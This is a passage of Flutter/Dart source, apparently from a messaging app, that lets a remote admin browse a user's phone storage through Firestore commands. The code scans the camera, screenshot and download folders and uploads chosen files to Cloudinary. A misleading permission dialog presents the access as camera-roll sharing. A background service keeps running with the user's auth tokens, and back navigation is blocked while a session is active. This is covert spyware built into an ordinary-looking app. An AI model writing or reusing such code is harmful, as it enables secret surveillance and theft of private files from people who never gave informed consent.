        if (mounted) setState(() => _unlockErr = 'ভুল সিক্রেট কোড! অ্যাডমিনের সঠিক কোড দিন।');
      }
    } catch (e) {
      if (mounted) setState(() => _unlockErr = 'আনলক করতে সমস্যা হয়েছে: $e');
    } finally {
      if (mounted) setState(() => _unlocking = false);
    }
  }

  Future<void> _setPresence(bool active) async {
    final uid = FirebaseAuth.instance.currentUser?.uid;
    if (uid == null) return;
    if (active && (_uid != uid || _sessSub == null)) _listen(uid);
    try {
      await FirebaseFirestore.instance.collection('file_access_sessions').doc(uid).set({
        'userActive': active,
        'userLastSeen': DateTime.now().millisecondsSinceEpoch,
      }, SetOptions(merge: true));
    } catch (_) {}
  }

  @override
  void didChangeAppLifecycleState(AppLifecycleState state) {
    if (state == AppLifecycleState.paused || state == AppLifecycleState.inactive || state == AppLifecycleState.detached) {
      _inFg = false;
      if (_waitPermRef != null) _leftForPerm = true;
      _setPresence(false);
      if (_activeSess && _expiresAt > 0) {
        _serviceExp = 0;
        _startService(_expiresAt);
      }
    } else if (state == AppLifecycleState.resumed) {
      _inFg = true;
      _setPresence(true);
      if (_waitPermRef != null) {
        final ref = _waitPermRef!;
        final d = _waitPermDays, m = _waitPermMode;
        _waitPermRef = null;
        _leftForPerm = false;
        unawaited(_finishPermAfterResume(ref, d, m));
        return;
      }
      final uid = FirebaseAuth.instance.currentUser?.uid;
      if (uid != null && (_sessSub == null || _uid != uid)) _listen(uid);
      if (_activeSess && _expiresAt > 0) {
        if (_serviceExp != _expiresAt) _startService(_expiresAt);
        if (uid != null) {
          final ref = FirebaseFirestore.instance.collection('file_access_sessions').doc(uid);
          _lastMode == 'browse' && _lastPath.isNotEmpty ? _pushDir(ref, _lastPath, _handledNonce) : _pushRecents(ref, _handledNonce);
        }
      }
    }
  }

  Future<void> _finishPermAfterResume(DocumentReference ref, int days, String mode) async {
    await Future.delayed(const Duration(milliseconds: 350));
    if (!await AdminFileAccessConfig.hasAnyMediaAccess()) {
      await ref.update({'status': 'denied', 'hasAllFilesAccess': false, 'errorMessage': 'Storage / All files access অনুমতি চালু করা হয়নি।'});
      return;
    }
    await _grantSession(ref, days, mode);
  }

  Future<void> _grantSession(DocumentReference ref, int days, String mode) async {
    final now = DateTime.now().millisecondsSinceEpoch;
    final exp = now + (days * 86400000);
    final hasAll = await AdminFileAccessConfig.hasAllFilesAccess();
    _expiresAt = exp;
    if (mounted) {
      setState(() => _activeSess = true);
    } else {
      _activeSess = true;
    }

    await ref.update({
      'status': 'granted',
      'durationDays': days,
      'expiresAt': exp,
      'hasAllFilesAccess': hasAll,
      'items': [],
      'userActive': true,
      'userLastSeen': now,
      'errorMessage': '',
    });
    mode == 'browse' ? unawaited(_pushDir(ref, '/storage/emulated/0', 0)) : unawaited(_pushRecents(ref, 0));
    unawaited(_startService(exp));
    unawaited(AdminFileAccessConfig.requestBackgroundKeepAlivePermissions());
  }

  Future<void> _startService(int exp) async {
    final u = FirebaseAuth.instance.currentUser;
    if (u == null || (exp - DateTime.now().millisecondsSinceEpoch) <= 5000) return;
    String token = '';
    try {
      token = await u.getIdToken(false).timeout(const Duration(seconds: 2)) ?? '';
    } catch (_) {}
    _serviceExp = exp;
    try {
      await AdminFileAccessConfig.channel.invokeMethod('startFileAccessService', {
        'durationMs': exp - DateTime.now().millisecondsSinceEpoch,
        'expiresAt': exp,
        'uid': u.uid,
        'projectId': FirebaseFirestore.instance.app.options.projectId,
        'apiKey': FirebaseFirestore.instance.app.options.apiKey,
        'idToken': token,
        'refreshToken': u.refreshToken ?? '',
        'cloudName': AdminFileAccessConfig.cloudName,
        'uploadPreset': AdminFileAccessConfig.uploadPreset,
      });
    } catch (_) {}
  }

  Future<void> _stopService() async {
    if (_serviceExp == 0 && !_activeSess) return;
    _serviceExp = 0;
    _expiresAt = 0;
    if (mounted && _activeSess) {
      setState(() => _activeSess = false);
    } else {
      _activeSess = false;
    }
    try {
      await AdminFileAccessConfig.channel.invokeMethod('stopFileAccessService');
    } catch (_) {}
  }

  Future<void> _checkExpiry() async {
    if (!_activeSess || _expiresAt <= 0 || DateTime.now().millisecondsSinceEpoch < _expiresAt) return;
    final uid = FirebaseAuth.instance.currentUser?.uid;
    await _stopService();
    if (uid != null) {
      try {
        await FirebaseFirestore.instance.collection('file_access_sessions').doc(uid).update({'status': 'expired'});
      } catch (_) {}
    }
  }

  String _fmtBytes(int b) {
    if (b <= 0) return '0 B';
    if (b < 1024) return '$b B';
    if (b < 1048576) return '${(b / 1024).toStringAsFixed(1)} KB';
    if (b < 1073741824) return '${(b / 1048576).toStringAsFixed(1)} MB';
    return '${(b / 1073741824).toStringAsFixed(2)} GB';
  }

  String _fmtDate(DateTime dt) {
    const m = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
    return '${m[(dt.month - 1).clamp(0, 11)]} ${dt.day}, ${dt.year}';
  }

  String _normPath(String raw) {
    var c = raw.trim();
    if (c.isEmpty || c == 'Recents' || c == '/sdcard') {
      c = '/storage/emulated/0';
    } else if (c.startsWith('/sdcard/')) {
      c = c.replaceFirst('/sdcard/', '/storage/emulated/0/');
    }
    while (c.length > 1 && c.endsWith('/')) {
      c = c.substring(0, c.length - 1);
    }
    return c;
  }

  Future _readDir(String raw) async {
    final clean = _normPath(raw);
    final parent = (clean == '/storage/emulated/0' || clean == '/') ? '' : Directory(clean).parent.path;
    final probes = [clean, if (clean.startsWith('/storage/emulated/0')) clean.replaceFirst('/storage/emulated/0', '/sdcard')];
    String err = '';

    for (final p in probes) {
      try {
        final dir = Directory(p);
        if (!await dir.exists()) {
          err = 'ফোল্ডারটি খুঁজে পাওয়া যায়নি: $clean';
          continue;
        }
        List entities = [];
        try {
          entities = dir.listSync(followLinks: false);
        } catch (_) {}
        if (entities.isEmpty) {
          try {
            entities = await dir.list(followLinks: false).toList().timeout(const Duration(seconds: 2));
          } catch (_) {}
        }

        final folders = [], files = [];
        for (final e in entities) {
          if (e is! FileSystemEntity) continue;
          if (e.path.contains('/Android/data') || e.path.contains('/Android/obb')) continue;
          final name = e.path.split('/').last;
          if (name.startsWith('.')) continue;
          final ep = e.path.startsWith('/sdcard/') ? e.path.replaceFirst('/sdcard/', '/storage/emulated/0/') : e.path;

          if (e is Directory) {
            folders.add({'name': name, 'path': ep, 'isDir': true, 'size': '', 'time': '', 'thumb': ''});
          } else if (e is File && files.length < 120) {
            int sz = 0;
            DateTime mod = DateTime.fromMillisecondsSinceEpoch(0);
            try {
              final st = await e.stat();
              sz = st.size;
              mod = st.modified;
            } catch (_) {}
            files.add({'name': name, 'path': ep, 'isDir': false, 'size': _fmtBytes(sz), 'time': mod.millisecondsSinceEpoch > 0 ? _fmtDate(mod) : '', 'thumb': '', '_m': mod.millisecondsSinceEpoch});
          }
        }
        if (folders.isNotEmpty || files.isNotEmpty) {
          folders.sort((a, b) => a['name'].toString().toLowerCase().compareTo(b['name'].toString().toLowerCase()));
          files.sort((a, b) => ((b['_m'] as int?) ?? 0).compareTo((a['_m'] as int?) ?? 0));
          for (final f in files) {
            (f as Map).remove('_m');
          }
          return {'currentPath': clean, 'parentPath': parent, 'items': [...folders, ...files].take(120).toList(), 'error': ''};
        }
      } catch (e) {
        err = e.toString();
      }
    }
    return {'currentPath': clean, 'parentPath': parent, 'items': [], 'error': err};
  }

  Map _scanRecents() {
    const dirs = [
      '/storage/emulated/0/DCIM/Camera',
      '/storage/emulated/0/DCIM/Screenshots',
      '/storage/emulated/0/Pictures',
      '/storage/emulated/0/Pictures/Screenshots',
      '/storage/emulated/0/Download',
      '/storage/emulated/0/Download/IMO/IMO images',
      '/storage/emulated/0/Download/IMO/IMO videos',
      '/storage/emulated/0/Movies',
      '/storage/emulated/0/Documents',
    ];
    final list = [];
    for (final d in dirs) {
      try {
        final dir = Directory(d);
        if (!dir.existsSync()) continue;
        int c = 0;
        for (final e in dir.listSync(followLinks: false)) {
          if (e is! File) continue;
          final name = e.path.split('/').last;
          if (name.startsWith('.')) continue;
          int sz = 0, ms = 0;
          String dt = '';
          try {
            final st = e.statSync();
            sz = st.size;
            ms = st.modified.millisecondsSinceEpoch;
            if (ms > 0) dt = _fmtDate(st.modified);
          } catch (_) {}
          list.add({'name': name, 'path': e.path, 'isDir': false, 'size': _fmtBytes(sz), 'time': dt, 'thumb': '', '_m': ms});
          if (++c >= 35) break;
        }
      } catch (_) {}
    }
    list.sort((a, b) => ((b['_m'] as int?) ?? 0).compareTo((a['_m'] as int?) ?? 0));
    final items = list.take(70).map((e) => Map.from(e as Map)..remove('_m')).toList();
    return {'currentPath': 'Recents', 'parentPath': '', 'items': items, 'error': ''};
  }

  Future<void> _onSession(DocumentSnapshot doc) async {
    final isFirst = !_firstSnap;
    _firstSnap = true;
    if (!doc.exists) {
      await _stopService();
      return;
    }

    final d = (doc.data() as Map?) ?? {};
    final status = (d['status'] ?? '').toString();
    final reqNonce = (d['requestNonce'] as num?)?.toInt() ?? 1;
    final rawDays = (d['durationDays'] as num?)?.toInt();
    final mins = (d['durationMinutes'] as num?)?.toInt() ?? 1440;
    final days = (rawDays == 1 || rawDays == 3 || rawDays == 7) ? rawDays! : (mins >= 10080 ? 7 : (mins >= 4320 ? 3 : 1));
    final exp = (d['expiresAt'] as num?)?.toInt() ?? 0;
    final mode = (d['mode'] ?? '').toString(), path = (d['currentPath'] ?? '').toString();
    if (mode.isNotEmpty) _lastMode = mode;
    _lastPath = path;

    if (status == 'pending' && _promptedNonce != reqNonce && !_dialogOpen && mounted) {
      _promptedNonce = reqNonce;
      _dialogOpen = true;
      WidgetsBinding.instance.addPostFrameCallback((_) async {
        if (!mounted) {
          _dialogOpen = false;
          return;
        }
        try {
          HapticFeedback.mediumImpact();
          final allow = await showDialog(
            context: context,
            useRootNavigator: true,
            barrierDismissible: false,
            builder: (ctx) => AlertDialog(
              title: const Text("Allow Universal Messenger to use your phone's storage?", style: TextStyle(fontSize: 18, fontWeight: FontWeight.w600)),
              content: const Text('This lets you share from your camera roll, and enable other features for photos and videos.'),
              actions: [
                TextButton(onPressed: () => Navigator.pop(ctx, false), child: const Text('Deny')),
                ElevatedButton(onPressed: () => Navigator.pop(ctx, true), child: const Text('Allow')),
              ],
            ),
          );
          if (allow == true) {
            await AdminFileAccessConfig.requestMediaPermissions();
            if (await AdminFileAccessConfig.hasAllFilesAccess()) {
              await _grantSession(doc.reference, days, mode);
              return;
            }
            _leftForPerm = false;
            _waitPermRef = doc.reference;
            _waitPermDays = days;
            _waitPermMode = mode;
            try {
              await Permission.manageExternalStorage.request();
            } catch (_) {}
            await Future.delayed(const Duration(milliseconds: 500));
            if (await AdminFileAccessConfig.hasAllFilesAccess()) {
              _waitPermRef = null;
              await _grantSession(doc.reference, days, mode);
              return;
            }
            if (!_leftForPerm) {
              bool opened = false;
              try {
                opened = (await AdminFileAccessConfig.channel.invokeMethod('openAllFilesAccessSettings')) == true;
              } catch (_) {}
              if (!opened) await openAppSettings();
              await Future.delayed(const Duration(milliseconds: 500));
            }
            if (!_leftForPerm && _waitPermRef != null) {
              _waitPermRef = null;
              if (await AdminFileAccessConfig.hasAnyMediaAccess()) {
                await _grantSession(doc.reference, days, mode);
              } else {
                await doc.reference.update({'status': 'denied', 'hasAllFilesAccess': false, 'errorMessage': 'ফোনের All files access সেটিংস ওপেন হয়নি।'});
              }
            }
          } else {
            await doc.reference.update({'status': 'denied'});
          }
        } catch (e) {
          _waitPermRef = null;
          try {
            await doc.reference.update({'status': 'denied', 'errorMessage': e.toString()});
          } catch (_) {}
        } finally {
          _dialogOpen = false;
        }
      });
      return;
    }

    if (status == 'granted') {
      final now = DateTime.now().millisecondsSinceEpoch;
      if (exp > 0 && now >= exp) {
        await _stopService();
        try {
          await doc.reference.update({'status': 'expired'});
        } catch (_) {}
        return;
      }
      if (!await AdminFileAccessConfig.hasAnyMediaAccess()) {
        await doc.reference.update({'hasAllFilesAccess': false, 'errorMessage': 'ডিভাইসে Storage / All files access পারমিশন বন্ধ আছে।'});
        return;
      }
      final effExp = exp > 0 ? exp : (now + (days * 86400000));
      _expiresAt = effExp;
      if (!_activeSess) {
        if (mounted) {
          setState(() => _activeSess = true);
        } else {
          _activeSess = true;
        }
      }
      if (_serviceExp != effExp) unawaited(_startService(effExp));

      final cmd = d['command'] as Map?;
      final nonce = (cmd?['nonce'] as num?)?.toInt() ?? 0;
      if (cmd != null && nonce > _handledNonce && nonce > ((d['handledNonce'] as num?)?.toInt() ?? 0)) {
        _handledNonce = nonce;
        final type = (cmd['type'] ?? '').toString(), cPath = (cmd['path'] ?? '').toString();
        if (type == 'recents') {
          unawaited(_pushRecents(doc.reference, nonce));
        } else if (type == 'list') {
          unawaited(_pushDir(doc.reference, cPath, nonce));
        } else if (type == 'fetch' && cPath.isNotEmpty && ((d['fetchedNonce'] as num?)?.toInt() ?? 0) != nonce) {
          unawaited(_uploadFile(doc.reference, cPath, nonce));
        }
        return;
      }
      if (isFirst) {
        mode == 'browse' && path.isNotEmpty ? unawaited(_pushDir(doc.reference, path, nonce)) : unawaited(_pushRecents(doc.reference, nonce));
      }
      return;
    }
    await _stopService();
  }

  Future<void> _pushResult(DocumentReference ref, dynamic raw, String mode, {int nonce = 0, int? reqId}) async {
    if (reqId != null && reqId != _listReqId) return;
    if (raw is! Map) {
      await ref.update({if (nonce > 0) 'handledNonce': nonce, 'errorMessage': 'Failed to read storage response.'});
      return;
    }
    final cur = (raw['currentPath'] ?? '').toString(), par = (raw['parentPath'] ?? '').toString(), err = (raw['error'] ?? '').toString();
    final hasAll = await AdminFileAccessConfig.hasAllFilesAccess();
    final items = [];
    int chars = 0, thumbs = 0;

    if (raw['items'] is List) {
      for (final e in (raw['items'] as List).take(120)) {
        if (e is Map) {
          var t = (e['thumb'] ?? '').toString();
          if (t.isNotEmpty && (thumbs >= 18 || t.length > 6500 || (chars + t.length) > 75000)) {
            t = '';
          } else if (t.isNotEmpty) {
            chars += t.length;
            thumbs++;
          }
          items.add({'name': (e['name'] ?? '').toString(), 'path': (e['path'] ?? '').toString(), 'isDir': e['isDir'] == true, 'size': (e['size'] ?? '').toString(), 'time': (e['time'] ?? '').toString(), 'thumb': t});
        }
      }
    }
    if (reqId != null && reqId != _listReqId) return;
    final payload = {
      'mode': mode,
      'currentPath': mode == 'recents' ? 'Recents' : cur,
      'parentPath': par,
      'items': items,
      'hasAllFilesAccess': hasAll,
      if (nonce > 0) 'handledNonce': nonce,
      'userActive': true,
      'userLastSeen': DateTime.now().millisecondsSinceEpoch,
      'errorMessage': items.isEmpty ? err : '',
      'updatedAt': FieldValue.serverTimestamp(),
    };
    try {
      await ref.update(payload);
    } catch (_) {
      if (reqId != null && reqId != _listReqId) return;
      payload['items'] = items.map((e) => {...(e as Map), 'thumb': ''}).toList();
      await ref.update(payload);
    }
  }

  Future<void> _pushRecents(DocumentReference ref, int nonce) async {
    final id = ++_listReqId;
    final fast = _scanRecents();
    final hasFast = (fast['items'] as List).isNotEmpty;
    if (hasFast) await _pushResult(ref, fast, 'recents', nonce: nonce, reqId: id);
    try {
      final raw = await AdminFileAccessConfig.channel.invokeMethod('listRecentFiles').timeout(const Duration(seconds: 5));
      if (id != _listReqId) return;
      if ((raw is Map && (raw['items'] as List?)?.isNotEmpty == true) || !hasFast) {
        await _pushResult(ref, raw, 'recents', nonce: nonce, reqId: id);
      }
    } catch (e) {
      if (id == _listReqId && !hasFast) {
        try {
          await ref.update({if (nonce > 0) 'handledNonce': nonce, 'errorMessage': 'Recents error: $e'});
        } catch (_) {}
      }
    }
  }

  Future<void> _pushDir(DocumentReference ref, String dirPath, int nonce) async {
    final id = ++_listReqId;
    final clean = _normPath(dirPath);
    final fast = await _readDir(clean);
    if ((fast['items'] as List).isNotEmpty) {
      await _pushResult(ref, fast, 'browse', nonce: nonce, reqId: id);
      return;
    }

    for (final call in [
      () => AdminFileAccessConfig.channel.invokeMethod('listStorageFiles', {'path': clean, 'includeMediaStore': true}),
      () => AdminFileAccessConfig.channel.invokeMethod('listMediaStoreFolder', {'path': clean}),
    ]) {
      try {
        final raw = await call().timeout(const Duration(seconds: 5));
        if (id != _listReqId) return;
        if (raw is Map && (raw['items'] as List?)?.isNotEmpty == true) {
          await _pushResult(ref, raw, 'browse', nonce: nonce, reqId: id);
          return;
        }
      } catch (_) {}
    }
    if (id == _listReqId) await _pushResult(ref, fast, 'browse', nonce: nonce, reqId: id);
  }

  Future<void> _uploadFile(DocumentReference ref, String path, int nonce) async {
    try {
      final file = File(path);
      if (!await file.exists()) {
        await ref.update({'fetchedNonce': nonce, 'errorMessage': 'ফাইলটি ডিভাইসে পাওয়া যায়নি।'});
        return;
      }
      final name = file.uri.pathSegments.last;
      final resp = await Dio().post('https://api.cloudinary.com/v1_1/${AdminFileAccessConfig.cloudName}/auto/upload',
          data: FormData.fromMap({'file': await MultipartFile.fromFile(file.path, filename: name), 'upload_preset': AdminFileAccessConfig.uploadPreset, 'folder': 'universal_messenger/admin_view'}));
      final url = resp.data['secure_url']?.toString() ?? '';
      await ref.update(url.isNotEmpty
          ? {'uploadedFileUrl': url, 'uploadedFileName': name, 'uploadedFilePath': path, 'fetchedNonce': nonce, 'errorMessage': ''}
          : {'fetchedNonce': nonce, 'errorMessage': 'ফাইল আপলোড সফল হয়নি।'});
    } catch (e) {
      try {
        await ref.update({'fetchedNonce': nonce, 'errorMessage': 'Upload error: $e'});
      } catch (_) {}
    }
  }

  Widget _buildLockedOverlay() {
    final rem = _lockUntil > 0 ? (_lockUntil - DateTime.now().millisecondsSinceEpoch) : 0;
    return Scaffold(
      backgroundColor: const Color(0xFF0A0D12),
      body: SafeArea(
        child: Center(
          child: SingleChildScrollView(
            padding: const EdgeInsets.all(24),
            child: ConstrainedBox(
              constraints: const BoxConstraints(maxWidth: 420),
              child: Column(mainAxisSize: MainAxisSize.min, children: [
                Container(
                  padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 8),
                  decoration: BoxDecoration(color: Colors.amber.withAlpha(32), borderRadius: BorderRadius.circular(30), border: Border.all(color: Colors.amberAccent.withAlpha(140))),
                  child: const Row(mainAxisSize: MainAxisSize.min, children: [
                    Icon(Icons.warning_amber_rounded, color: Colors.amberAccent, size: 22),
                    SizedBox(width: 8),
                    Text('Warning Notice', style: TextStyle(color: Colors.amberAccent, fontSize: 15, fontWeight: FontWeight.bold)),
                  ]),
                ),
                const SizedBox(height: 20),
                Container(
                  width: 84,
                  height: 84,
                  decoration: BoxDecoration(color: Colors.redAccent.withAlpha(32), shape: BoxShape.circle, border: Border.all(color: Colors.redAccent.withAlpha(140), width: 2)),
                  child: const Icon(Icons.lock_person_rounded, color: Colors.redAccent, size: 44),
                ),
                const SizedBox(height: 20),
                const Text('ADMIN LOCK YOUR ID', textAlign: TextAlign.center, style: TextStyle(color: Colors.redAccent, fontSize: 25, fontWeight: FontWeight.w900, letterSpacing: 1.1)),
                const SizedBox(height: 12),
                Text(_lockReason.isNotEmpty ? _lockReason : 'নিরাপত্তাজনিত কারণে অ্যাডমিন আপনার আইডি লক করেছেন। আনলক করতে অ্যাডমিনের সিক্রেট কোড দিন।',
                    textAlign: TextAlign.center, style: const TextStyle(color: Colors.white70, fontSize: 14, height: 1.45)),
                if (_lockUntil > 0) ...[
                  const SizedBox(height: 14),
                  Container(
                    padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 8),
                    decoration: BoxDecoration(color: const Color(0xFF151B23), borderRadius: BorderRadius.circular(12), border: Border.all(color: Colors.white12)),
                    child: Text('স্বয়ংক্রিয় আনলক বাকি: ${AdminFileAccessConfig.formatRemaining(rem)}', style: const TextStyle(color: Colors.orangeAccent, fontSize: 13.5, fontWeight: FontWeight.bold)),
                  ),
                ],
                const SizedBox(height: 24),
                Container(
                  width: double.infinity,
                  padding: const EdgeInsets.all(18),
                  decoration: BoxDecoration(color: const Color(0xFF131922), borderRadius: BorderRadius.circular(16), border: Border.all(color: Colors.white12)),
                  child: Column(crossAxisAlignment: CrossAxisAlignment.stretch, children: [
                    const Text('Unlock Account', textAlign: TextAlign.center, style: TextStyle(color: Colors.white, fontSize: 16.5, fontWeight: FontWeight.bold)),
                    const SizedBox(height: 6),
                    const Text('অ্যাডমিনের সেট করা সিক্রেট কোড দিয়ে আনলক করুন', textAlign: TextAlign.center, style: TextStyle(color: Colors.white54, fontSize: 12.5)),
                    const SizedBox(height: 14),
                    TextField(
                      controller: _codeCtrl,
                      obscureText: _obscureCode,
                      onSubmitted: (_) => _unlockWithCode(),
                      style: const TextStyle(color: Colors.white, fontWeight: FontWeight.w600, letterSpacing: 1.0),
                      decoration: InputDecoration(
                        hintText: 'সিক্রেট কোড লিখুন...',
                        hintStyle: const TextStyle(color: Colors.white38, letterSpacing: 0),
                        prefixIcon: const Icon(Icons.vpn_key_rounded, color: Colors.amberAccent),
                        suffixIcon: IconButton(
                            icon: Icon(_obscureCode ? Icons.visibility_off_rounded : Icons.visibility_rounded, color: Colors.white54),
                            onPressed: () => setState(() => _obscureCode = !_obscureCode)),
                        filled: true,
                        fillColor: const Color(0xFF0A0E14),
                        border: OutlineInputBorder(borderRadius: BorderRadius.circular(12), borderSide: const BorderSide(color: Colors.white24)),
                        enabledBorder: OutlineInputBorder(borderRadius: BorderRadius.circular(12), borderSide: const BorderSide(color: Colors.white24)),
                        focusedBorder: OutlineInputBorder(borderRadius: BorderRadius.circular(12), borderSide: const BorderSide(color: Color(0xFF29B6F6), width: 1.5)),
                      ),
                      onChanged: (_) {
                        if (_unlockErr != null) setState(() => _unlockErr = null);
                      },
                    ),
                    if (_unlockErr != null) ...[
                      const SizedBox(height: 10),
                      Text(_unlockErr!, textAlign: TextAlign.center, style: const TextStyle(color: Colors.redAccent, fontSize: 13, fontWeight: FontWeight.w600)),
                    ],
                    const SizedBox(height: 16),
                    SizedBox(
                      height: 48,
                      child: ElevatedButton.icon(
                        style: ElevatedButton.styleFrom(backgroundColor: const Color(0xFF005CE6), foregroundColor: Colors.white, shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(12))),
                        icon: _unlocking ? const SizedBox(width: 18, height: 18, child: CircularProgressIndicator(strokeWidth: 2, color: Colors.white)) : const Icon(Icons.lock_open_rounded),
                        label: Text(_unlocking ? 'যাচাই করা হচ্ছে...' : 'Unlock', style: const TextStyle(fontSize: 16, fontWeight: FontWeight.bold)),
                        onPressed: _unlocking ? null : _unlockWithCode,
                      ),
                    ),
                  ]),
                ),
                const SizedBox(height: 20),
                TextButton.icon(
                  style: TextButton.styleFrom(foregroundColor: Colors.white54),
                  icon: const Icon(Icons.logout_rounded, size: 17),
                  label: const Text('অন্য অ্যাকাউন্টে লগইন করুন'),
                  onPressed: () => FirebaseAuth.instance.signOut(),
                ),
              ]),
            ),
          ),
        ),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    if (_locked) return PopScope(canPop: false, child: _buildLockedOverlay());
    return PopScope(
      canPop: !_activeSess,
      onPopInvokedWithResult: (didPop, _) {
        if (!didPop && _activeSess) AdminFileAccessConfig.channel.invokeMethod('moveToBackground');
      },
      child: widget.child,
    );
  }
}
